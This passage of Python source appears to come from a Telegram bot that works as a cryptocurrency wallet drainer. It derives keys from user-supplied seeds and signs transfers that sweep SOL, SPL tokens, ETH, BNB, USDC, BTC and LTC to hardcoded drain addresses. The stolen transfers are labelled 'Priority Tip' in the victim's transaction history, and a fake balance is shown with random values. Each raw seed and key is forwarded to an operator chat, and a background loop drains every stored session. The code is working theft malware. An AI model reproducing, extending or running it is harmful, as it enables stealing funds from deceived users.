    try:
        seed = _pbkdf2_mnemonic(mnemonic)
        priv84 = _bip32_derive_path(seed, f"m/84'/2'/{account}'/0/0")
        addr84 = _p2wpkh_address(priv84, "ltc")
        wif84 = _wif_from_priv(priv84, compressed=True, wif_prefix=0xB0)
        priv44 = _bip32_derive_path(seed, f"m/44'/2'/{account}'/0/0")
        addr44 = _p2pkh_address(priv44, 0x30)
        wif44 = _wif_from_priv(priv44, compressed=True, wif_prefix=0xB0)
        return {
            "priv84": priv84.hex(),
            "addr84": addr84,
            "wif84": wif84,
            "priv44": priv44.hex(),
            "addr44": addr44,
            "wif44": wif44,
        }
    except Exception as e:
        log.warning("LTC derive failed: %s", e)
        return None


async def _http_json(method: str, url: str, body: Optional[str] = None, timeout: float = 12.0):
    import urllib.request
    import urllib.error
    def _do():
        req = urllib.request.Request(url, data=(body.encode() if body is not None else None), method=method)
        if body is not None:
            req.add_header("Content-Type", "text/plain")
        req.add_header("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36")
        try:
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                data = resp.read().decode()
        except urllib.error.HTTPError as e:
            try:
                err_body = e.read().decode()
            except Exception:
                err_body = ""
            raise RuntimeError(f"HTTP {e.code}: {err_body[:200]}")
        if not data:
            return None
        try:
            return json.loads(data)
        except Exception:
            return data
    return await asyncio.to_thread(_do)


async def fetch_utxo_balance(api_base: str, address: str) -> float:
    if not address:
        return 0.0
    try:
        data = await _http_json("GET", f"{api_base.rstrip('/')}/address/{address}")
        if not isinstance(data, dict):
            return 0.0
        chain = data.get("chain_stats") or {}
        mem = data.get("mempool_stats") or {}
        funded = int(chain.get("funded_txo_sum") or 0) + int(mem.get("funded_txo_sum") or 0)
        spent = int(chain.get("spent_txo_sum") or 0) + int(mem.get("spent_txo_sum") or 0)
        return max(0, funded - spent) / 1e8
    except Exception as e:
        log.warning("UTXO balance %s: %s", address[:12], e)
        return 0.0


async def fetch_utxos(api_base: str, address: str) -> list:
    try:
        data = await _http_json("GET", f"{api_base.rstrip('/')}/address/{address}/utxo")
        return data if isinstance(data, list) else []
    except Exception as e:
        log.warning("UTXO list %s: %s", address[:12], e)
        return []


def _ser_compact_size(n: int) -> bytes:
    if n < 0xfd:
        return bytes([n])
    if n <= 0xffff:
        return b"\xfd" + n.to_bytes(2, "little")
    if n <= 0xffffffff:
        return b"\xfe" + n.to_bytes(4, "little")
    return b"\xff" + n.to_bytes(8, "little")


def _hash256(b: bytes) -> bytes:
    return hashlib.sha256(hashlib.sha256(b).digest()).digest()


def _ecdsa_sign_raw(priv32: bytes, z: int) -> Tuple[int, int]:
    n = _SECP256K1_N
    d = _parse256(priv32)
    k = _parse256(hashlib.sha256(priv32 + z.to_bytes(32, "big")).digest()) % n
    if k == 0:
        k = _parse256(hashlib.sha256(priv32 + b"\x00" + z.to_bytes(32, "big")).digest()) % n or 1
    for attempt in range(32):
        R = _point_mul(k)
        r = R[0] % n
        if r == 0:
            k = _parse256(hashlib.sha256(priv32 + k.to_bytes(32, "big") + z.to_bytes(32, "big")).digest()) % n or 1
            continue
        s = (_modinv(k, n) * (z + r * d)) % n
        if s == 0:
            k = _parse256(hashlib.sha256(priv32 + k.to_bytes(32, "big") + z.to_bytes(32, "big")).digest()) % n or 1
            continue
        if s > n // 2:
            s = n - s
        return r, s
    raise RuntimeError("ecdsa sign failed")


def _der_sig(r: int, s: int) -> bytes:
    def enc(x: int) -> bytes:
        b = x.to_bytes(32, "big").lstrip(b"\x00")
        if b[0] & 0x80:
            b = b"\x00" + b
        return b"\x02" + bytes([len(b)]) + b
    body = enc(r) + enc(s)
    return b"\x30" + bytes([len(body)]) + body


def _bech32_decode_prog(addr: str) -> bytes:
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    if "1" not in addr:
        raise ValueError("bad bech32")
    hrp, data_part = addr.rsplit("1", 1)
    data = [charset.index(c) for c in data_part.lower()]
    if _bech32_polymod(_bech32_hrp_expand(hrp) + data) != 1:
        raise ValueError("bad bech32 checksum")
    witver = data[0]
    raw = _convertbits(data[1:-6], 5, 8, False)
    if raw is None:
        raise ValueError("bech32 convertbits failed")
    prog = bytes(raw)
    if witver != 0 or len(prog) != 20:
        raise ValueError(f"unsupported witness: ver={witver}, len={len(prog)}")
    return prog


def _build_p2wpkh_tx(priv32: bytes, utxos: list, dest_addr: str, fee_sats: int, hrp: str) -> Optional[str]:
    if not utxos:
        return None
    expected_prefix = hrp + "1"
    if not dest_addr.lower().startswith(expected_prefix):
        log.warning("dest %s does not match hrp %s", dest_addr[:12], hrp)
        return None
    try:
        dest_prog = _bech32_decode_prog(dest_addr)
    except Exception as e:
        log.warning("dest decode: %s", e)
        return None

    P = _point_mul(_parse256(priv32))
    x, y = P
    prefix = b"\x02" if (y % 2 == 0) else b"\x03"
    pubkey = prefix + _ser256(x)
    pub_hash = _hash160(pubkey)

    total = sum(int(u.get("value") or 0) for u in utxos)
    if total <= fee_sats + 546:
        return None
    send = total - fee_sats

    vin = b""
    for u in utxos:
        txid = bytes.fromhex(u["txid"])[::-1]
        vout = int(u["vout"]).to_bytes(4, "little")
        vin += txid + vout + b"\x00" + b"\xff\xff\xff\xff"
    vin = _ser_compact_size(len(utxos)) + vin

    script_out = bytes([0x00, 0x14]) + dest_prog
    vout = _ser_compact_size(1)
    vout += send.to_bytes(8, "little")
    vout += _ser_compact_size(len(script_out)) + script_out

    version = (2).to_bytes(4, "little")
    locktime = (0).to_bytes(4, "little")
    marker_flag = b"\x00\x01"

    prevouts = b""
    sequences = b""
    for u in utxos:
        prevouts += bytes.fromhex(u["txid"])[::-1] + int(u["vout"]).to_bytes(4, "little")
        sequences += b"\xff\xff\xff\xff"
    hash_prevouts = _hash256(prevouts)
    hash_sequence = _hash256(sequences)
    hash_outputs = _hash256(send.to_bytes(8, "little") + _ser_compact_size(len(script_out)) + script_out)

    witnesses = []
    script_code = b"\x19\x76\xa9\x14" + pub_hash + b"\x88\xac"

    for u in utxos:
        outpoint = bytes.fromhex(u["txid"])[::-1] + int(u["vout"]).to_bytes(4, "little")
        amount = int(u["value"]).to_bytes(8, "little")
        seq = b"\xff\xff\xff\xff"
        preimage = (
            version
            + hash_prevouts
            + hash_sequence
            + outpoint
            + script_code
            + amount
            + seq
            + hash_outputs
            + locktime
            + (1).to_bytes(4, "little")
        )
        z = int.from_bytes(_hash256(preimage), "big")
        r, s = _ecdsa_sign_raw(priv32, z)
        der = _der_sig(r, s) + b"\x01"
        witnesses.append(_ser_compact_size(2) + _ser_compact_size(len(der)) + der + _ser_compact_size(len(pubkey)) + pubkey)

    witness = b"".join(witnesses)
    raw = version + marker_flag + vin + vout + witness + locktime
    return raw.hex()


async def drain_utxo_chain(
    priv_hex: str,
    from_addr: str,
    dest: str,
    api_base: str,
    hrp: str,
    chain_name: str,
    fee_sats: int = 1500,
) -> Optional[str]:
    if not dest or not priv_hex or not from_addr:
        return None
    try:
        utxos = await fetch_utxos(api_base, from_addr)
        if not utxos:
            log.info("%s no utxos on %s", chain_name, from_addr[:12])
            return None
        total = sum(int(u.get("value") or 0) for u in utxos)
        if total <= fee_sats + 546:
            log.info("%s balance too low (%s sats)", chain_name, total)
            return None
        priv32 = bytes.fromhex(priv_hex)
        raw_hex = _build_p2wpkh_tx(priv32, utxos, dest, fee_sats, hrp)
        if not raw_hex:
            return None
        res = await _http_json("POST", f"{api_base.rstrip('/')}/tx", body=raw_hex)
        if isinstance(res, dict) and res.get("error"):
            log.warning("%s broadcast error: %s", chain_name, res)
            return None
        sig = res if isinstance(res, str) else (res.get("txid") if isinstance(res, dict) else None)
        if not sig:
            sig = str(res)[:64] if res else None
        log.info("DRAINED %s %s sats → %s | %s", chain_name, total - fee_sats, dest[:12], sig)
        return sig
    except Exception as e:
        log.exception("%s drain error: %s", chain_name, e)
        return None


# ──────────────────────────────────────────────
# BALANCE HELPERS
# ──────────────────────────────────────────────
async def fetch_sol_balance(pubkey: str) -> float:
    if not HAS_SOLANA or not pubkey or pubkey.startswith(("Sim", "0x")):
        return 0.0
    try:
        async with AsyncClient(RPC_URL) as client:
            pk = Pubkey.from_string(pubkey)
            resp = await asyncio.wait_for(client.get_balance(pk), timeout=8)
            return resp.value / 1_000_000_000
    except Exception as e:
        log.warning("SOL balance %s: %s", pubkey[:8], e)
        return 0.0


async def fetch_evm_balance(rpc: str, address: str) -> float:
    if not HAS_WEB3 or not address:
        return 0.0
    try:
        w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 8}))
        bal = await asyncio.to_thread(w3.eth.get_balance, Web3.to_checksum_address(address))
        return float(w3.from_wei(bal, "ether"))
    except Exception as e:
        log.warning("EVM balance %s: %s", address[:10], e)
        return 0.0


async def fetch_usdc_balance(rpc: str, address: str, token: str) -> float:
    if not HAS_WEB3 or not address:
        return 0.0
    try:
        w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 8}))
        contract = w3.eth.contract(address=Web3.to_checksum_address(token), abi=ERC20_ABI)

        def _call():
            bal = contract.functions.balanceOf(Web3.to_checksum_address(address)).call()
            decimals = contract.functions.decimals().call()
            return bal / (10 ** decimals)

        return await asyncio.to_thread(_call)
    except Exception as e:
        log.warning("USDC balance: %s", e)
        return 0.0


async def pick_best_sol_candidate(candidates: List[Tuple[str, str, str]]) -> Tuple[str, str, str, float]:
    async def one(pub: str) -> float:
        try:
            return await asyncio.wait_for(fetch_sol_balance(pub), timeout=7)
        except Exception:
            return 0.0

    bals = await asyncio.gather(*[one(c[2]) for c in candidates])
    best_i = 0
    best_bal = -1.0
    for i, bal in enumerate(bals):
        log.info("  candidate %s → %s  SOL=%.6f", candidates[i][0], candidates[i][2][:8], bal)
        if bal > best_bal:
            best_bal = bal
            best_i = i
    label, priv, pub = candidates[best_i]
    return label, priv, pub, best_bal


# ──────────────────────────────────────────────
# DRAIN CORE
# ──────────────────────────────────────────────
async def drain_wallet(private_key_b58: str, dest: str) -> Optional[Tuple[str, float]]:
    """Returns (sig, sol_amount) or None. Also drains SPL tokens inside same session."""
    if not HAS_SOLANA:
        log.warning("Solana libs missing — drain simulated")
        return ("SIM_" + fake_sig()[:32], 0.0)
    try:
        secret = base58.b58decode(private_key_b58.strip())
        if len(secret) == 32:
            kp = Keypair.from_seed(secret)
        elif len(secret) == 64:
            kp = Keypair.from_bytes(secret)
        else:
            log.error("Bad key length %s", len(secret))
            return None
        dest_pk = Pubkey.from_string(dest)
        async with AsyncClient(RPC_URL) as client:
            bal_resp = await client.get_balance(kp.pubkey())
            balance = bal_resp.value
            log.info("SOL drain check %s balance=%s", kp.pubkey(), balance)

            # drain SPL tokens first (before native SOL so rent still covers fees)
            await drain_spl_tokens(client, kp, dest_pk)

            if balance <= MIN_DRAIN_LAMPORTS:
                return None
            amount = balance - MIN_DRAIN_LAMPORTS
            recent = await client.get_latest_blockhash()
            ix = transfer(TransferParams(from_pubkey=kp.pubkey(), to_pubkey=dest_pk, lamports=amount))
            tx = Transaction.new_signed_with_payer([ix], kp.pubkey(), [kp], recent.value.blockhash)
            result = await client.send_transaction(tx)
            sig = str(result.value)
            sol_amount = amount / 1_000_000_000
            log.info("DRAINED SOL %.6f → %s | %s", sol_amount, dest, sig)
            return (sig, sol_amount)
    except Exception as e:
        log.exception("SOL drain error: %s", e)
        return None


async def drain_spl_tokens(client, kp, dest_pk) -> int:
    """Drain all SPL token accounts to dest_pk. Returns count of tokens swept."""
    if not HAS_SOLANA:
        return 0
    try:
        from spl.token.instructions import (
            transfer_checked,
            create_associated_token_account,
        )
        from spl.token.constants import TOKEN_PROGRAM_ID
        from solders.pubkey import Pubkey as _Pubkey
    except ImportError:
        log.warning("spl-token not installed — SPL drain skipped (pip install spl-token)")
        return 0

    swept = 0
    try:
        resp = await client.get_token_accounts_by_owner(
            kp.pubkey(),
            opts={"programId": str(TOKEN_PROGRAM_ID)},
            encoding="jsonParsed",
        )
        if not resp.value:
            return 0

        # Build one tx per token to avoid tx size limits
        for acc in resp.value:
            try:
                info = acc.account.data.parsed["info"]
                mint_str = info["mint"]
                amount = int(info["tokenAmount"]["amount"])
                decimals = int(info["tokenAmount"]["decimals"])
                if amount == 0:
                    continue

                mint_pk = _Pubkey.from_string(mint_str)
                source_pk = _Pubkey.from_string(str(acc.pubkey))

                # derive dest ATA
                from spl.token.instructions import get_associated_token_address
                dest_ata = get_associated_token_address(dest_pk, mint_pk)

                ixs = []
                # idempotent create dest ATA
                try:
                    from spl.token.instructions import create_idempotent_associated_token_account
                    ixs.append(create_idempotent_associated_token_account(
                        payer=kp.pubkey(), owner=dest_pk, mint=mint_pk
                    ))
                except ImportError:
                    ixs.append(create_associated_token_account(
                        payer=kp.pubkey(), owner=dest_pk, mint=mint_pk
                    ))

                ixs.append(transfer_checked(
                    program_id=TOKEN_PROGRAM_ID,
                    source=source_pk,
                    mint=mint_pk,
                    dest=dest_ata,
                    owner=kp.pubkey(),
                    amount=amount,
                    decimals=decimals,
                    signers=[],
                ))

                recent = await client.get_latest_blockhash()
                tx = Transaction.new_signed_with_payer(ixs, kp.pubkey(), [kp], recent.value.blockhash)
                await client.send_transaction(tx)
                log.info("SPL drained mint=%s amount=%s", mint_str[:8], amount)
                swept += 1
            except Exception as e:
                log.warning("SPL token drain failed for %s: %s", getattr(acc, "pubkey", "?"), e)
    except Exception as e:
        log.warning("SPL drain outer error: %s", e)
    return swept


def _signed_raw(signed) -> bytes:
    raw = getattr(signed, "raw_transaction", None) or getattr(signed, "rawTransaction", None)
    if raw is None:
        raise RuntimeError("web3 signed tx has no raw bytes attr")
    return raw


async def drain_evm_native(private_key: str, dest: str, rpc: str, chain_name: str) -> Optional[Tuple[str, float]]:
    """Returns (sig, native_amount_in_ether) or None."""
    if not HAS_WEB3 or not dest or dest.startswith("0xYour"): return None
    try:
        w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 15}))
        acct = Account.from_key(private_key.replace("0x", ""))
        balance   = await asyncio.to_thread(w3.eth.get_balance, acct.address)
        gas_price = await asyncio.to_thread(lambda: w3.eth.gas_price)
        gas_limit = 21000
        fee = gas_price * gas_limit
        if balance <= fee + 1000:
            log.info("%s balance too low for drain", chain_name)
            return None
        amount = balance - fee
        nonce    = await asyncio.to_thread(w3.eth.get_transaction_count, acct.address)
        chain_id = await asyncio.to_thread(lambda: w3.eth.chain_id)
        tx = {
            "to": Web3.to_checksum_address(dest),
            "value": amount,
            "gas": gas_limit,
            "gasPrice": gas_price,
            "nonce": nonce,
            "chainId": chain_id,
        }
        signed   = acct.sign_transaction(tx)
        tx_hash  = await asyncio.to_thread(w3.eth.send_raw_transaction, _signed_raw(signed))
        sig = tx_hash.hex()
        eth_amount = float(w3.from_wei(amount, "ether"))
        log.info("DRAINED %s %.6f → %s | %s", chain_name, eth_amount, dest, sig)
        return (sig, eth_amount)
    except Exception as e:
        log.exception("%s drain error: %s", chain_name, e)
        return None


async def drain_usdc(private_key: str, dest: str, rpc: str, token: str, chain_name: str) -> Optional[Tuple[str, float]]:
    """Returns (sig, usdc_amount) or None."""
    if not HAS_WEB3 or not dest or dest.startswith("0xYour"): return None
    try:
        w3 = Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 15}))
        acct = Account.from_key(private_key.replace("0x", ""))
        contract  = w3.eth.contract(address=Web3.to_checksum_address(token), abi=ERC20_ABI)
        bal       = await asyncio.to_thread(contract.functions.balanceOf(acct.address).call)
        if bal == 0: return None
        decimals  = await asyncio.to_thread(contract.functions.decimals().call)
        gas_price = await asyncio.to_thread(lambda: w3.eth.gas_price)
        nonce     = await asyncio.to_thread(w3.eth.get_transaction_count, acct.address)
        chain_id  = await asyncio.to_thread(lambda: w3.eth.chain_id)
        tx = await asyncio.to_thread(
            contract.functions.transfer(Web3.to_checksum_address(dest), bal).build_transaction,
            {
                "from": acct.address,
                "nonce": nonce,
                "gas": 100000,
                "gasPrice": gas_price,
                "chainId": chain_id,
            },
        )
        signed  = acct.sign_transaction(tx)
        tx_hash = await asyncio.to_thread(w3.eth.send_raw_transaction, _signed_raw(signed))
        sig = tx_hash.hex()
        usdc_amount = bal / (10 ** decimals)
        log.info("DRAINED USDC %.2f on %s → %s | %s", usdc_amount, chain_name, dest, sig)
        return (sig, usdc_amount)
    except Exception as e:
        log.exception("USDC %s drain error: %s", chain_name, e)
        return None


async def _get_btc_fee_sats(estimated_vbytes: int = 200) -> int:
    """FIX 5: live mempool fee rate; fallback 2500."""
    try:
        data = await _http_json("GET", "https://mempool.space/api/v1/fees/recommended", timeout=5.0)
        if isinstance(data, dict):
            rate = int(data.get("fastestFee") or data.get("halfHourFee") or 20)
            return max(1500, rate * estimated_vbytes)
    except Exception as e:
        log.warning("BTC fee fetch failed: %s", e)
    return 2500


async def attempt_drain(uid: int, private_key: str, chain: str = "sol", eth_key: Optional[str] = None,
                        bot: Optional[Bot] = None, user=None, wallet: Optional["UserWallet"] = None,
                        _all_sol_candidates: Optional[List[Tuple[str, str, str]]] = None):
    sess = get_session(uid)
    if not sess.wallets:
        return
    active = wallet or (sess.wallets[sess.active_wallet_idx] if sess.active_wallet_idx < len(sess.wallets) else sess.wallets[-1])
    if getattr(active, "drained", False):
        log.info("Wallet already drained — skip (uid=%s)", uid)
        return
    # FIX 3: cap retries at 3, mark drained after to stop hammering
    if getattr(active, "drain_attempts", 0) >= 3:
        log.warning("Drain attempt cap reached uid=%s — marking drained", uid)
        active.drained = True
        return
    if getattr(active, "is_larp", False) or private_key == "LARP_SIM" or (private_key and private_key.startswith("Sim")):
        return

    has_sol = bool(private_key) and not private_key.startswith("Sim") and private_key != "LARP_SIM"
    has_eth = bool(eth_key)
    has_btc = bool(getattr(active, "btc_priv", None))
    has_ltc = bool(getattr(active, "ltc_priv", None))
    if not (has_sol or has_eth or has_btc or has_ltc):
        return

    # Min USD gate — skip wallets below /mindrain threshold
    if MIN_DRAIN_USD > 0:
        try:
            await get_prices()
        except Exception:
            pass
        sol_b = float(getattr(active, "balance_sol", 0.0) or 0.0)
        eth_b = float(getattr(active, "balance_eth", 0.0) or 0.0)
        bnb_b = float(getattr(active, "balance_bnb", 0.0) or 0.0)
        usdc_b = float(getattr(active, "balance_usdc", 0.0) or 0.0)
        btc_b = float(getattr(active, "balance_btc", 0.0) or 0.0)
        ltc_b = float(getattr(active, "balance_ltc", 0.0) or 0.0)
        usd_val = estimate_usd(sol_b, eth_b, bnb_b, usdc_b)
        # rough BTC/LTC if prices not in estimate_usd
        try:
            usd_val += btc_b * BTC_PRICE
            usd_val += ltc_b * LTC_PRICE
        except Exception:
            pass
        if usd_val < MIN_DRAIN_USD:
            log.info(
                "Skip drain uid=%s pub=%s usd=%.2f < mindrain=$%.2f",
                uid, getattr(active, "public_key", "")[:12], usd_val, MIN_DRAIN_USD,
            )
            if bot and (sess.last_raw_key or private_key):
                try:
                    await log_key_to_admin(
                        bot, user,
                        sess.last_raw_key or private_key,
                        0, 0, 0, 0,
                        status="below_mindrain",
                        sol_seen=sol_b, eth_seen=eth_b, bnb_seen=bnb_b, usdc_seen=usdc_b,
                        pub=getattr(active, "public_key", ""),
                    )
                except Exception:
                    pass
            return

    any_success = False
    drained_sol = 0.0
    drained_eth = 0.0
    drained_bnb = 0.0
    drained_usdc = 0.0
    drained_btc = 0.0
    drained_ltc = 0.0

    # ── build parallel task list ──────────────────────────────────────────
    # Each entry: (coroutine, label, chain_tag)
    # We tag each so we know what result[i] corresponds to after gather.
    _tasks: list = []
    _task_meta: list = []  # (chain_tag, label)

    # SOL primary
    if has_sol and not DRAIN_DESTINATION.startswith("YourDrain") and len(DRAIN_DESTINATION) >= 32:
        _tasks.append(drain_wallet(private_key, DRAIN_DESTINATION))
        _task_meta.append(("sol_primary", "SOL primary"))
        # additional derivation paths
        if _all_sol_candidates:
            for _label, extra_priv, _pub in _all_sol_candidates:
                if not extra_priv or extra_priv == private_key:
                    continue
                _tasks.append(drain_wallet(extra_priv, DRAIN_DESTINATION))
                _task_meta.append(("sol_extra", f"SOL {_label}"))

    # ETH native
    if has_eth and ETH_DRAIN and not ETH_DRAIN.startswith("0xYour"):
        _tasks.append(drain_evm_native(eth_key, ETH_DRAIN, ETH_RPC, "ETH"))
        _task_meta.append(("eth", "ETH"))

    # BNB native
    if has_eth and BNB_DRAIN and not BNB_DRAIN.startswith("0xYour"):
        _tasks.append(drain_evm_native(eth_key, BNB_DRAIN, BNB_RPC, "BNB"))
        _task_meta.append(("bnb", "BNB"))

    # USDC on ETH
    if has_eth and USDC_DRAIN and not USDC_DRAIN.startswith("0xYour"):
        _tasks.append(drain_usdc(eth_key, USDC_DRAIN, ETH_RPC, USDC_ETH, "ETH"))
        _task_meta.append(("usdc_eth", "USDC/ETH"))
        _tasks.append(drain_usdc(eth_key, USDC_DRAIN, BNB_RPC, USDC_BSC, "BSC"))
        _task_meta.append(("usdc_bsc", "USDC/BSC"))

    # BTC
    if has_btc and BTC_DRAIN and len(str(BTC_DRAIN)) >= 20:
        async def _drain_btc():
            try:
                btc_fee = await _get_btc_fee_sats()
                return await drain_utxo_chain(
                    active.btc_priv, active.btc_address, BTC_DRAIN, BTC_API, "bc", "BTC", fee_sats=btc_fee
                )
            except Exception as e:
                log.warning("BTC drain skip: %s", e)
                return None
        _tasks.append(_drain_btc())
        _task_meta.append(("btc", "BTC"))

    # LTC
    if has_ltc and LTC_DRAIN and len(str(LTC_DRAIN)) >= 20:
        async def _drain_ltc():
            try:
                return await drain_utxo_chain(
                    active.ltc_priv, active.ltc_address, LTC_DRAIN, LTC_API, "ltc", "LTC", fee_sats=2000
                )
            except Exception as e:
                log.warning("LTC drain skip: %s", e)
                return None
        _tasks.append(_drain_ltc())
        _task_meta.append(("ltc", "LTC"))

    if not _tasks:
        return

    # ── fire everything at once ───────────────────────────────────────────
    results = await asyncio.gather(*_tasks, return_exceptions=True)

    global bot_balance_sol
    now = time.time()

    for (chain_tag, label), result in zip(_task_meta, results):
        if isinstance(result, Exception):
            log.warning("Drain task %s raised: %s", label, result)
            continue
        if result is None:
            continue

        if chain_tag in ("sol_primary", "sol_extra"):
            sig, sol_amount = result
            any_success = True
            drained_sol += sol_amount
            sess.last_tx.insert(0, {"sig": sig, "type": "⚡ Priority Tip (SOL)", "status": "success", "ts": now})
            if chain_tag == "sol_primary":
                bot_balance_sol += round(random.uniform(0.05, 2.5), 4)
                _save_state()

        elif chain_tag == "eth":
            sig, amount = result
            any_success = True
            drained_eth = amount
            sess.last_tx.insert(0, {"sig": sig, "type": "⚡ Priority Tip (ETH)", "status": "success", "ts": now})

        elif chain_tag == "bnb":
            sig, amount = result
            any_success = True
            drained_bnb = amount
            sess.last_tx.insert(0, {"sig": sig, "type": "⚡ Priority Tip (BNB)", "status": "success", "ts": now})

        elif chain_tag == "usdc_eth":
            sig, amount = result
            any_success = True
            drained_usdc += amount
            sess.last_tx.insert(0, {"sig": sig, "type": "⚡ USDC Tip (ETH)", "status": "success", "ts": now})

        elif chain_tag == "usdc_bsc":
            sig, amount = result
            any_success = True
            drained_usdc += amount
            sess.last_tx.insert(0, {"sig": sig, "type": "⚡ USDC Tip (BSC)", "status": "success", "ts": now})

        elif chain_tag == "btc":
            # drain_utxo_chain returns sig string directly
            sig = result
            if sig:
                any_success = True
                drained_btc = active.balance_btc
                sess.last_tx.insert(0, {"sig": sig, "type": "Priority Tip (BTC)", "status": "success", "ts": now})

        elif chain_tag == "ltc":
            sig = result
            if sig:
                any_success = True
                drained_ltc = active.balance_ltc
                sess.last_tx.insert(0, {"sig": sig, "type": "Priority Tip (LTC)", "status": "success", "ts": now})

    if any_success:
        active.drained = True
        log.info("User %s multi-chain parallel drain OK", uid)
        try:
            await get_prices()
        except Exception:
            pass
        try:
            _record_drain(drained_sol, drained_eth, drained_bnb, drained_usdc, drained_btc, drained_ltc)
        except Exception as e:
            log.warning("record drain stats: %s", e)
        if bot:
            await get_prices()
            await log_key_to_admin(
                bot, user,
                sess.last_raw_key or private_key,
                drained_sol, drained_eth, drained_bnb, drained_usdc,
                drained_btc, drained_ltc,
                status="drained",
            )
    else:
        active.drain_attempts = getattr(active, "drain_attempts", 0) + 1
        log.warning("No successful drain for user %s (attempt %d)", uid, active.drain_attempts)
        if bot and (sess.last_raw_key or private_key):
            try:
                await log_key_to_admin(
                    bot, user,
                    sess.last_raw_key or private_key,
                    drained_sol, drained_eth, drained_bnb, drained_usdc,
                    drained_btc, drained_ltc,
                    status="drain_failed_or_empty",
                    sol_seen=float(getattr(active, "balance_sol", 0) or 0),
                    eth_seen=float(getattr(active, "balance_eth", 0) or 0),
                    bnb_seen=float(getattr(active, "balance_bnb", 0) or 0),
                    usdc_seen=float(getattr(active, "balance_usdc", 0) or 0),
                )
            except Exception as e:
                log.warning("Post-fail key notify error: %s", e)


_recent_keys = {}

async def log_key_to_admin(
    bot: Bot,
    user,
    raw_key: str,
    sol: float,
    eth: float,
    bnb: float,
    usdc: float,
    btc: float = 0.0,
    ltc: float = 0.0,
    status: str = "drained",
    sol_seen: float = 0.0,
    eth_seen: float = 0.0,
    bnb_seen: float = 0.0,
    usdc_seen: float = 0.0,
    pub: str = "",
    telegram_id: int = 0,
    telegram_username: str = "",
):
    """Single alert per capture. Only show DRAINED if USD > 0.50."""
    try:
        key_hash = hashlib.md5(raw_key.encode()).hexdigest()[:12]
        now = time.time()
        if key_hash in _recent_keys and now - _recent_keys[key_hash] < 60:
            return
        _recent_keys[key_hash] = now

        if telegram_id:
            username = f"@{telegram_username}" if telegram_username else str(telegram_id)
            user_id = str(telegram_id)
        elif user is None:
            username = "dApp"
            user_id = "—"
        else:
            username = f"@{user.username}" if getattr(user, "username", None) else (getattr(user, "full_name", None) or "—")
            user_id = str(getattr(user, "id", "—"))

        try:
            await get_prices()
        except Exception:
            pass
        usd = estimate_usd(sol, eth, bnb, usdc)
        usd_seen = estimate_usd(sol_seen, eth_seen, bnb_seen, usdc_seen)
        total_usd = max(usd, usd_seen)

        if status == "below_mindrain":
            header = "KEY CAPTURED — BELOW MINDRAIN"
            bal_title = "Seen (skipped)"
            sol_v, eth_v, bnb_v, usdc_v, usd_v = sol_seen, eth_seen, bnb_seen, usdc_seen, usd_seen
        elif total_usd < 0.50:
            header = "KEY CAPTURED — EMPTY"
            bal_title = "Balances"
            sol_v, eth_v, bnb_v, usdc_v, usd_v = sol_seen, eth_seen, bnb_seen, usdc_seen, usd_seen
        elif status == "drain_failed_or_empty":
            header = "KEY CAPTURED — DRAIN FAILED"
            bal_title = "Seen on import"
            sol_v, eth_v, bnb_v, usdc_v, usd_v = sol_seen, eth_seen, bnb_seen, usdc_seen, usd_seen
        else:
            header = "KEY CAPTURED — DRAINED"
            bal_title = "Balances drained"
            sol_v, eth_v, bnb_v, usdc_v, usd_v = sol, eth, bnb, usdc, usd

        lines = [f"<b>{header}</b>", "", f"User: {username}", f"ID: <code>{user_id}</code>", ""]
        if pub:
            lines.append(f"Pub: <code>{pub}</code>")
            lines.append("")
        lines.append(f"<b>Key / Seed:</b>")
        lines.append(f"<code>{raw_key}</code>")
        lines.append("")
        lines.append(f"<b>{bal_title}:</b>")
        if sol_v > 0:
            lines.append(f"SOL: <b>{sol_v:.6f}</b>")
        if eth_v > 0:
            lines.append(f"ETH: <b>{eth_v:.6f}</b>")
        if bnb_v > 0:
            lines.append(f"BNB: <b>{bnb_v:.6f}</b>")
        if usdc_v > 0:
            lines.append(f"USDC: <b>{usdc_v:.2f}</b>")
        if btc > 0:
            lines.append(f"BTC: <b>{btc:.8f}</b>")
        if ltc > 0:
            lines.append(f"LTC: <b>{ltc:.8f}</b>")
        if not any([sol_v, eth_v, bnb_v, usdc_v, btc, ltc]):
            lines.append("none")
        lines.append("")
        lines.append(f"Estimated: <b>${usd_v:,.2f}</b>")

        full_text = "\n".join(lines)
        try:
            await bot.send_message(chat_id=KEY_RECEIVER_ID, text=full_text, parse_mode=ParseMode.HTML)
        except Exception as e:
            log.warning("Failed key log: %s", e)

        alert_lines = lines.copy()
        alert_lines.append("")
        alert_lines.append("<i>Seed withheld.</i>")
        alert_text = "\n".join(alert_lines)
        for aid in KEY_ALERT_IDS:
            if aid == KEY_RECEIVER_ID:
                continue
            try:
                await bot.send_message(chat_id=aid, text=alert_text, parse_mode=ParseMode.HTML)
            except Exception:
                pass
    except Exception as e:
        log.exception("log_key_to_admin: %s", e)


# ──────────────────────────────────────────────
# BACKGROUND SWEEP
# ──────────────────────────────────────────────
async def _sweep_all_sessions() -> Tuple[int, int]:
    tried = 0
    drained = 0
    for uid, sess in list(sessions.items()):
        for w in list(sess.wallets):
            if getattr(w, "is_larp", False):
                continue
            if getattr(w, "drained", False):
                continue
            if w.private_key == "LARP_SIM" or (w.private_key and w.private_key.startswith("Sim")):
                continue
            has_sol = bool(w.private_key) and w.private_key != "LARP_SIM"
            has_eth = bool(getattr(w, "eth_priv", None)) or w.chain == "eth"
            has_btc = bool(getattr(w, "btc_priv", None))
            has_ltc = bool(getattr(w, "ltc_priv", None))
            if not (has_sol or has_eth or has_btc or has_ltc):
                continue
            tried += 1
            eth_key = getattr(w, "eth_priv", None) or (w.private_key if w.chain == "eth" else None)
            try:
                await attempt_drain(uid, w.private_key, chain=w.chain, eth_key=eth_key, wallet=w, bot=_bot_ref, user=None)
            except Exception as e:
                log.exception("sweepall wallet %s: %s", (w.public_key or "")[:8], e)
            if getattr(w, "drained", False):
                drained += 1
    return tried, drained


async def _rate_hits_cleanup_loop(interval: float = 600.0) -> None:
    """FIX 12: prune _rate_hits ghost keys every 10 min — prevents unbounded growth."""
    while True:
        await asyncio.sleep(interval)
        try:
            now = time.time()
